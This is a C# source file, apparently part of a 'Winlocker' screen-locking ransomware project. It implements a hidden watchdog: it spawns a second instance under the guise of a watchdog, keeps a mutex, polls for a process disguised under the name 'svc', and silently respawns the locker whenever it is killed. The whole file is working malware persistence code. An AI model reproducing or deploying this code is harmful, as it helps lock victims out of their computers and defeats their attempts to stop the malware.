using System.Diagnostics;
using System.Threading;

namespace Winlocker;

internal static class Watchdog
{
    private const string PipeName = "VantaWinlockerWD";

    public static void StartParent()
    {
        // spawn second instance masquerading as watchdog
        try
        {
            var psi = new ProcessStartInfo
            {
                FileName = Config.ExePath,
                Arguments = "--watchdog",
                UseShellExecute = false,
                CreateNoWindow = true,
            };
            Process.Start(psi);
        }
        catch (Exception ex) { Logger.Write($"watchdog spawn: {ex.Message}"); }
    }

    public static void WatchdogLoop()
    {
        var mutex = new Mutex(true, "VantaWinlockerWD_Mutex", out bool created);
        if (!created) { Environment.Exit(0); }
        while (true)
        {
            Thread.Sleep(1500);
            var procs = Process.GetProcessesByName("svc");
            bool found = false;
            foreach (var p in procs)
            {
                try
                {
                    if (p.Id == Environment.ProcessId) continue;
                    if (p.MainModule?.FileName == Config.ExePath) { found = true; break; }
                }
                catch { }
            }
            if (!found)
            {
                try
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = Config.ExePath,
                        UseShellExecute = false,
                        CreateNoWindow = true,
                    });
                    Logger.Write("watchdog respawned locker");
                }
                catch (Exception ex) { Logger.Write($"watchdog respawn fail: {ex.Message}"); }
            }
        }
    }
}
